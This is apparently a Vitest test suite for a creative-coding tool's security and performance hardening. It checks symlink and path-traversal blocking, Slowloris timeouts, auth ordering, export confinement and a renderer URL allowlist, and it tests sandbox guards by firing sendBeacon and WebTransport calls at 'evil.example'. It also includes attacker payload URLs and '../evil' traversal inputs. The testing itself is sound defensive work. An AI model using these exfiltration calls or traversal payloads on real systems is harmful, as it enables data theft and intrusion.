import { afterEach, describe, expect, it, vi } from 'vitest';
import fs from 'node:fs';
import fsp from 'node:fs/promises';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import vm from 'node:vm';
import Database from 'better-sqlite3';

import { normalizePath, resolveOutputPath } from '../../src/utils/normalizePath.js';
import { TuiBridgeServer } from '../../src/tui-bridge/TuiBridgeServer.js';
import { TuiBridgeService } from '../../src/tui-bridge/TuiBridgeService.js';
import { HeadlessRenderer, isAllowedRenderRequestUrl } from '../../src/render/HeadlessRenderer.js';
import { RevideoRenderer } from '../../src/render/RevideoRenderer.js';
import { VideoRenderError } from '../../src/render/VideoRenderer.js';
import { MapElites } from '../../src/evolution/MapElites.js';
import { NoveltyArchive } from '../../src/evolution/NoveltyArchive.js';
import { DreamResearchJournal } from '../../src/dreaming/research/DreamResearchJournal.js';
import { frozenExperiment } from './dreaming/dreamResearchFixtures.js';

const nativeFetch = (globalThis as typeof globalThis & { __liminalNativeFetch?: typeof fetch }).__liminalNativeFetch
  ?? globalThis.fetch.bind(globalThis);

describe('Wave 4C security and performance hardening', () => {
  const tempRoots: string[] = [];
  const activeServers: TuiBridgeServer[] = [];

  async function makeTempDir(prefix: string): Promise<string> {
    const dir = await fsp.mkdtemp(path.join(os.tmpdir(), prefix));
    tempRoots.push(dir);
    return dir;
  }

  afterEach(async () => {
    while (activeServers.length > 0) {
      const server = activeServers.pop()!;
      await server.stop().catch(() => undefined);
    }
    while (tempRoots.length > 0) {
      const dir = tempRoots.pop()!;
      await fsp.rm(dir, { recursive: true, force: true }).catch(() => undefined);
    }
  });

  describe('normalizePath symlink containment', () => {
    it('blocks symlinks inside baseDir pointing outside (existing and dangling targets)', async () => {
      const root = await makeTempDir('wave4c-norm-');
      const base = path.join(root, 'base');
      const outside = path.join(root, 'outside');
      await fsp.mkdir(base, { recursive: true });
      await fsp.mkdir(outside, { recursive: true });
      await fsp.writeFile(path.join(outside, 'secret.txt'), 'secret');

      // Symlink pointing to an existing directory outside baseDir
      await fsp.symlink(outside, path.join(base, 'escape-dir'));
      expect(() => normalizePath(base, 'escape-dir/secret.txt')).toThrow('Path traversal or escape not allowed');
      expect(() => normalizePath(base, 'escape-dir/new-file.txt')).toThrow('Path traversal or escape not allowed');

      // Dangling symlink pointing to a non-existent file outside baseDir
      await fsp.symlink(path.join(outside, 'not-created-yet.txt'), path.join(base, 'dangling-escape'));
      expect(() => normalizePath(base, 'dangling-escape')).toThrow('Path traversal or escape not allowed');

      // Symlink staying strictly inside baseDir remains permitted
      const insideDir = path.join(base, 'safe');
      await fsp.mkdir(insideDir, { recursive: true });
      await fsp.symlink(insideDir, path.join(base, 'internal-link'));
      const resolvedInside = normalizePath(base, 'internal-link/ok.txt');
      expect(resolvedInside).toBe(path.join(fs.realpathSync(base), 'internal-link', 'ok.txt'));

      // Non-existent baseDir under a symlinked parent resolves cleanly
      const symlinkedParent = path.join(root, 'parent-alias');
      await fsp.symlink(base, symlinkedParent);
      const futureBase = path.join(symlinkedParent, 'output');
      const resolvedFuture = normalizePath(futureBase, 'sketch.html');
      expect(resolvedFuture).toBe(path.join(fs.realpathSync(base), 'output', 'sketch.html'));

      // Null bytes are rejected
      expect(() => normalizePath(base, 'sketch\0.html')).toThrow('Path traversal or escape not allowed');

      // resolveOutputPath blocks absolute symlink escape too
      expect(() => resolveOutputPath(base, path.join(base, 'escape-dir', 'secret.txt')))
        .toThrow('Output path must be inside the project directory or ~/.sinter');
    });
  });

  describe('TuiBridgeServer and PreviewEndpoints hardening', () => {
    async function startBridge(bodyTimeoutMs = 150): Promise<{ server: TuiBridgeServer; baseUrl: string; port: number }> {
      const bridge = new TuiBridgeService();
      const server = new TuiBridgeServer(bridge, { port: 0, host: '127.0.0.1', bodyTimeoutMs });
      await server.start();
      activeServers.push(server);
      const baseUrl = server.address;
      const port = Number(new URL(baseUrl).port);
      return { server, baseUrl, port };
    }

    it('rejects stalled Slowloris bodies with 408 timeout', async () => {
      const { port } = await startBridge(80);
      const status = await new Promise<number>((resolve, reject) => {
        const req = http.request({
          host: '127.0.0.1',
          port,
          method: 'POST',
          path: '/api/tui/session',
          headers: {
            'Content-Type': 'application/json',
            'Content-Length': '512',
          },
        }, (res) => {
          res.resume();
          res.on('end', () => resolve(res.statusCode ?? 0));
        });
        req.on('error', reject);
        req.write('{"partial":');
        // Deliberately leave body unfinished to simulate Slowloris
      });
      expect(status).toBe(408);
    });

    it('enforces Bearer auth BEFORE reading body on transfer-promotion endpoints', async () => {
      const { port } = await startBridge(2_000);
      for (const route of [
        '/api/tui/session/sess-1/transfer-promotion/open',
        '/api/tui/session/sess-1/transfer-promotion',
      ]) {
        const started = Date.now();
        const status = await new Promise<number>((resolve, reject) => {
          let watchdog: ReturnType<typeof setTimeout> | undefined;
          const req = http.request({
            host: '127.0.0.1',
            port,
            method: 'POST',
            path: route,
            headers: {
              'Content-Type': 'application/json',
              'Content-Length': '4096',
            },
          }, (res) => {
            res.resume();
            res.on('end', () => {
              clearTimeout(watchdog);
              req.destroy();
              resolve(res.statusCode ?? 0);
            });
          });
          req.on('error', () => { /* expected when server responds before body ends */ });
          req.write('{"stalled":true');
          watchdog = setTimeout(() => {
            req.destroy();
            reject(new Error(`Timed out waiting for immediate 401 on ${route}`));
          }, 1_000);
        });
        expect(status).toBe(401);
        expect(Date.now() - started).toBeLessThan(800);
      }
    });

    it('rejects malformed URI params with 400 across /api/tui/* routes', async () => {
      const { baseUrl } = await startBridge();
      const resGet = await nativeFetch(`${baseUrl}/api/tui/session/%E0%A4%A/transfer-promotion`);
      expect(resGet.status).toBe(400);

      const resPost = await nativeFetch(`${baseUrl}/api/tui/session/%E0%A4%A/transfer-promotion/open`, {
        method: 'POST',
        headers: { Authorization: 'Bearer fake-owner-token', 'Content-Type': 'application/json' },
        body: '{}',
      });
      expect(resPost.status).toBe(400);
    });

    it('omits Strict-Transport-Security and upgrade-insecure-requests on plain HTTP loopback', async () => {
      const { baseUrl } = await startBridge();
      const res = await nativeFetch(`${baseUrl}/`);
      expect(res.status).toBe(200);
      expect(res.headers.get('strict-transport-security')).toBeNull();
      const csp = res.headers.get('content-security-policy') ?? '';
      expect(csp).toContain("default-src 'self'");
      expect(csp).not.toContain('upgrade-insecure-requests');
      expect(res.headers.get('x-content-type-options')).toBe('nosniff');
      expect(res.headers.get('x-frame-options')).toBe('DENY');
    });

    it('returns 400 on malformed non-empty JSON while preserving empty POST bodies', async () => {
      const { baseUrl } = await startBridge();

      // Empty POST body remains accepted on /api/tui/session and /api/preview/versions
      const created = await nativeFetch(`${baseUrl}/api/tui/session`, { method: 'POST', body: '' });
      expect(created.status).toBe(201);
      const session = await created.json() as { sessionId: string };

      const emptyVersions = await nativeFetch(`${baseUrl}/api/preview/versions`, { method: 'POST', body: '' });
      expect(emptyVersions.status).toBe(200);

      // Malformed non-empty JSON must return 400 (never silently coerce to {} or throw 500)
      for (const endpoint of [
        '/api/preview/versions',
        '/api/sandbox/run',
        '/api/export',
        `/api/tui/session/${encodeURIComponent(session.sessionId)}/input`,
        `/api/tui/session/${encodeURIComponent(session.sessionId)}/artist-review`,
      ]) {
        const bad = await nativeFetch(`${baseUrl}${endpoint}`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: '{malformed-json',
        });
        expect(bad.status).toBe(400);
      }
    });

    it('confines /api/export strictly to output/ and rejects cwd or parent escapes', async () => {
      const { baseUrl } = await startBridge();
      const sketch = 'function setup() { createCanvas(200, 200); } function draw() { background(0); fill(255, 0, 0); ellipse(width / 2, height / 2, 80, 80); }';

      const parentEscape = await nativeFetch(`${baseUrl}/api/export`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ code: sketch, format: 'html', outputPath: '../escape.html' }),
      });
      expect(parentEscape.status).toBe(400);

      const cwdEscape = await nativeFetch(`${baseUrl}/api/export`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          code: sketch,
          format: 'html',
          outputPath: path.join(process.cwd(), 'outside-output-dir.html'),
        }),
      });
      expect(cwdEscape.status).toBe(400);

      const projectEscape = await nativeFetch(`${baseUrl}/api/export`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ code: sketch, format: 'html', projectName: '../evil' }),
      });
      expect(projectEscape.status).toBe(400);

      const uniqueFile = `wave4c-confined-${Date.now()}.html`;
      const ok = await nativeFetch(`${baseUrl}/api/export`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ code: sketch, format: 'html', outputPath: uniqueFile }),
      });
      expect(ok.status).toBe(200);
      const data = await ok.json() as { path: string };
      const outputRoot = fs.realpathSync(path.join(process.cwd(), 'output'));
      expect(data.path).toBe(path.join(outputRoot, uniqueFile));
      await fsp.unlink(data.path).catch(() => undefined);
    });
  });

  describe('RevideoRenderer renderViaCanvasCapture budget validation', () => {
    it('rejects non-positive timeoutMs with VideoRenderError RENDER_TIMEOUT', async () => {
      const renderer = new RevideoRenderer();
      const err = await renderer
        .render('export default makeScene2D("S", function* () {});', '/tmp/revideo-zero.mp4', { timeoutMs: 0 })
        .then(() => null, (e: unknown) => e);
      expect(err).toBeInstanceOf(VideoRenderError);
      expect((err as VideoRenderError).code).toBe('RENDER_TIMEOUT');
    });
  });

  describe('HeadlessRenderer containment hardening', () => {
    it('blocks blanket raw.githubusercontent.com while permitting only Strudel Dirt-Samples', () => {
      expect(isAllowedRenderRequestUrl('https://raw.githubusercontent.com/attacker/evil/main/payload.js', 'assets-only')).toBe(false);
      expect(isAllowedRenderRequestUrl('https://raw.githubusercontent.com/attacker/evil/main/payload.js', 'isolated')).toBe(false);
      expect(isAllowedRenderRequestUrl('http://raw.githubusercontent.com/tidalcycles/Dirt-Samples/master/strudel.json', 'assets-only')).toBe(false);
      expect(isAllowedRenderRequestUrl('https://raw.githubusercontent.com/tidalcycles/Dirt-Samples/master/strudel.json?leak=1', 'isolated')).toBe(false);
      expect(isAllowedRenderRequestUrl('https://raw.githubusercontent.com/tidalcycles/Dirt-Samples/../../attacker/repo/x.js', 'isolated')).toBe(false);
      expect(isAllowedRenderRequestUrl('https://raw.githubusercontent.com/tidalcycles/Dirt-Samples/%2e%2e/other/x.js', 'isolated')).toBe(false);

      expect(isAllowedRenderRequestUrl('https://raw.githubusercontent.com/tidalcycles/Dirt-Samples/master/strudel.json', 'assets-only')).toBe(true);
      expect(isAllowedRenderRequestUrl('https://raw.githubusercontent.com/tidalcycles/Dirt-Samples/master/strudel.json', 'isolated')).toBe(true);
      expect(isAllowedRenderRequestUrl('https://raw.githubusercontent.com/ritchse/tidal-drum-machines/main/machines/RolandTR909/rolandtr909-bd/Bassdrum-01.wav', 'isolated')).toBe(true);
      expect(isAllowedRenderRequestUrl('https://raw.githubusercontent.com/sgossner/VCSL/master/Struck%20Idiophones/Agogo%20Bells/agogo_low.wav', 'isolated')).toBe(true);
      expect(isAllowedRenderRequestUrl('https://raw.githubusercontent.com/felixroos/dough-samples/main/piano/A4.mp3', 'isolated')).toBe(true);
      expect(isAllowedRenderRequestUrl('https://raw.githubusercontent.com/ritchse/tidal-drum-machines/main/README.md', 'isolated')).toBe(false);
      expect(isAllowedRenderRequestUrl('https://raw.githubusercontent.com/felixroos/dough-samples/main/other.js', 'isolated')).toBe(false);
      expect(isAllowedRenderRequestUrl('https://raw.githubusercontent.com/sgossner/VCSL/master/sample.wav?leak=1', 'isolated')).toBe(false);
      expect(isAllowedRenderRequestUrl('https://strudel.b-cdn.net/piano.json', 'isolated')).toBe(true);
    });

    it('blocks WebTransport and navigator.sendBeacon and protects __liminalContainmentCensus', async () => {
      const scripts: string[] = [];
      const mockPage = {
        addInitScript: vi.fn(async (arg: { content: string }) => { scripts.push(arg.content); }),
        evaluate: vi.fn(async () => undefined),
      };
      const renderer = new HeadlessRenderer();
      const installFn = (renderer as unknown as {
        installContainmentGuards: (
          page: typeof mockPage,
          limits: {
            maximumEventListeners: number;
            maximumEvents: number;
            maximumTimers: number;
            maximumAudioContexts: number;
            maximumHeapBytes: number;
          },
          context?: undefined,
          probeToken?: string,
        ) => Promise<boolean>;
      }).installContainmentGuards.bind(renderer);

      const installed = await installFn(mockPage, {
        maximumEventListeners: 10,
        maximumEvents: 10,
        maximumTimers: 10,
        maximumAudioContexts: 2,
        maximumHeapBytes: 1024,
      }, undefined, 'secret-token-123');
      expect(installed).toBe(true);
      expect(scripts).toHaveLength(1);

      // Execute the real guard script inside an isolated VM context simulating a browser page
      class FakeEventTarget {
        addEventListener() { return undefined; }
        dispatchEvent() { return true; }
      }
      class FakeNavigator {
        sendBeacon() { return true; }
      }
      const fakeNavigator = new FakeNavigator();
      const sandbox: Record<string, unknown> = {
        EventTarget: FakeEventTarget,
        Navigator: FakeNavigator,
        navigator: fakeNavigator,
        setTimeout: () => 42,
        setInterval: () => 43,
        Object,
        Proxy,
        Reflect,
        Error,
        Promise,
        Number,
        Math,
      };
      sandbox.globalThis = sandbox;
      const context = vm.createContext(sandbox);
      vm.runInContext(scripts[0], context);

      // 1. WebTransport is blocked
      const webTransportErr = vm.runInContext(
        `(() => { try { new WebTransport('https://evil.example'); return 'allowed'; } catch (e) { return e.message; } })()`,
        context,
      );
      expect(webTransportErr).toBe('LIMINAL_NETWORK_DENIED');

      // 2. navigator.sendBeacon and Navigator.prototype.sendBeacon return false
      expect(vm.runInContext(`navigator.sendBeacon('https://evil.example', 'data')`, context)).toBe(false);
      expect(vm.runInContext(`Navigator.prototype.sendBeacon.call(navigator, 'https://evil.example', 'data')`, context)).toBe(false);

      // 3. __liminalContainmentCensus tracks real timers and cannot be overwritten or mutated by guest code
      vm.runInContext(`setTimeout(() => {}, 10); setTimeout(() => {}, 10);`, context);
      expect(vm.runInContext(`__liminalContainmentCensus.timers`, context)).toBe(2);

      const tamperOutcome = vm.runInContext(`(() => {
        'use strict';
        let replaceFailed = false;
        let mutateFailed = false;
        try { globalThis.__liminalContainmentCensus = { timers: 0 }; } catch { replaceFailed = true; }
        if (!replaceFailed) {
          // Node's vm global neither throws nor reports this strict assignment; the property must still be the accessor.
          const descriptor = Object.getOwnPropertyDescriptor(globalThis, '__liminalContainmentCensus');
          replaceFailed = typeof descriptor?.get === 'function' && descriptor.value === undefined;
        }
        try { globalThis.__liminalContainmentCensus.timers = 0; } catch { mutateFailed = true; }
        globalThis.__liminalReconcileProbeTimers('wrong-token', 2);
        return { replaceFailed, mutateFailed, timersAfterTamper: __liminalContainmentCensus.timers };
      })()`, context);
      expect(tamperOutcome).toEqual({ replaceFailed: true, mutateFailed: true, timersAfterTamper: 2 });

      // 4. Legitimate probe reconciliation with exact secret token deducts only the probe delta
      vm.runInContext(`globalThis.__liminalReconcileProbeTimers('secret-token-123', 1);`, context);
      expect(vm.runInContext(`__liminalContainmentCensus.timers`, context)).toBe(1);
    });
  });

  describe('MapElites avoids full-grid structuredClone on read-only queries', () => {
    it('does zero clones in getBehaviorDiversity and clones only returned subsets in queries', () => {
      const me = new MapElites([10, 10]);
      for (let x = 0; x < 10; x++) {
        for (let y = 0; y < 5; y++) {
          me.insert(
            `cell-${x}-${y}`,
            [(x + 0.5) / 10, (y + 0.5) / 10],
            (x * 5 + y + 1) / 50,
            [x / 10, y / 10, 1 - x / 10],
            'x'.repeat(256),
          );
        }
      }
      expect(me.size()).toBe(50);

      const cloneSpy = vi.spyOn(globalThis, 'structuredClone');
      try {
        const diversity = me.getBehaviorDiversity();
        expect(diversity).toBeGreaterThan(0);
        expect(cloneSpy).toHaveBeenCalledTimes(0);

        cloneSpy.mockClear();
        const diverse = me.getDiverseElite(3);
        expect(diverse).toHaveLength(3);
        expect(cloneSpy).toHaveBeenCalledTimes(3);

        // Returned cells are still detached from internal grid state
        const firstId = diverse[0].creationId;
        diverse[0].fitness = -999;
        const storedMatch = me.getAllCells().find(c => c.creationId === firstId);
        expect(storedMatch?.fitness).toBeGreaterThan(0);

        cloneSpy.mockClear();
        const similar = me.findSimilarByEmbedding([0.9, 0.4, 0.1], 4);
        expect(similar).toHaveLength(4);
        expect(cloneSpy).toHaveBeenCalledTimes(4);
      } finally {
        cloneSpy.mockRestore();
      }
    });
  });

  describe('NoveltyArchive O(1) artifactId dedup and symmetric retrieveNovelExamples', () => {
    it('deduplicates artifactId in O(1), re-admits after FIFO eviction, and matches exact k-NN scores', () => {
      const archive = new NoveltyArchive(3, 2);
      expect(archive.add([0.0, 0.0], { artifactId: 'a1' })).toBe(true);
      expect(archive.add([0.0, 0.0], { artifactId: 'a1' })).toBe(false);
      expect(archive.assess([0.2, 0.2], { artifactId: 'a1' })).toEqual({
        score: 0,
        sufficient: false,
        reason: 'duplicate-artifact',
        neighborRoots: 0,
      });

      expect(archive.add([0.5, 0.5], { artifactId: 'a2' })).toBe(true);
      expect(archive.add([1.0, 1.0], { artifactId: 'a3' })).toBe(true);
      // Evicts a1
      expect(archive.add([0.2, 0.8], { artifactId: 'a4' })).toBe(true);
      // a1 was evicted so it can be re-admitted
      expect(archive.add([0.1, 0.1], { artifactId: 'a1' })).toBe(true);

      // Verify retrieveNovelExamples matches exact brute-force leave-one-out k-NN
      const pts = [
        [0.0, 0.0, 0.0],
        [0.05, 0.05, 0.0],
        [0.1, 0.0, 0.05],
        [0.95, 0.9, 0.85],
        [0.5, 0.5, 0.5],
      ];
      const large = new NoveltyArchive(50, 2);
      for (const p of pts) large.add(p);

      const dist = (a: number[], b: number[]) =>
        Math.sqrt(a.reduce((s, v, idx) => s + (v - b[idx]) ** 2, 0)) / Math.sqrt(a.length);
      const expectedScores = pts
        .map((p, i) => {
          const ds = pts.filter((_, j) => j !== i).map(q => dist(p, q)).sort((a, b) => a - b);
          return { behavior: p, noveltyScore: (ds[0] + ds[1]) / 2 };
        })
        .sort((a, b) => b.noveltyScore - a.noveltyScore);

      const actual = large.retrieveNovelExamples(3);
      expect(actual).toHaveLength(3);
      for (let i = 0; i < 3; i++) {
        expect(actual[i].behavior).toEqual(expectedScores[i].behavior);
        expect(actual[i].noveltyScore).toBeCloseTo(expectedScores[i].noveltyScore, 12);
      }
    });
  });

  describe('DreamResearchJournal incremental projection and hash-chain equivalence', () => {
    it('maintains identical hash chains and projections without full-log replay per append', async () => {
      const dir = await makeTempDir('wave4c-journal-');
      const dbPath = path.join(dir, 'dream.sqlite');
      const journal = new DreamResearchJournal(dbPath);
      try {
        journal.append({
          aggregateId: 'dream-1',
          expectedRevision: 0,
          commandId: 'cmd-0',
          type: 'experiment-planned',
          payload: { plan: frozenExperiment() },
        });
        journal.append({
          aggregateId: 'dream-1',
          expectedRevision: 1,
          commandId: 'cmd-1',
          type: 'experiment-frozen',
          payload: { z: 2, a: 1 },
        });
        for (let i = 2; i < 50; i++) {
          journal.append({
            aggregateId: 'dream-1',
            expectedRevision: i,
            commandId: `cmd-${i}`,
            type: 'transport-started',
            payload: { step: i, metered: i % 2 === 0 },
          });
        }

        const allEvents = journal.events('dream-1');
        expect(allEvents).toHaveLength(50);
        const snap = journal.projection('dream-1');
        expect(snap.revision).toBe(50);
        expect(snap.state).toBe('frozen');
        expect(snap.attemptsStarted).toBe(24);

        // Corrupt the projection cache row directly and verify append recovers via full rebuild
        const rawDb = new Database(dbPath);
        rawDb.prepare('DELETE FROM dream_research_projections WHERE aggregate_id = ?').run('dream-1');
        rawDb.close();

        journal.append({
          aggregateId: 'dream-1',
          expectedRevision: 50,
          commandId: 'cmd-50',
          type: 'baseline-observed',
          payload: { ok: true },
        });
        const recovered = journal.projection('dream-1');
        expect(recovered.revision).toBe(51);
        expect(recovered.state).toBe('baseline-observed');
        expect(recovered.attemptsStarted).toBe(24);
        expect(journal.events('dream-1')).toHaveLength(51);
      } finally {
        journal.close();
      }
    });
  });
});
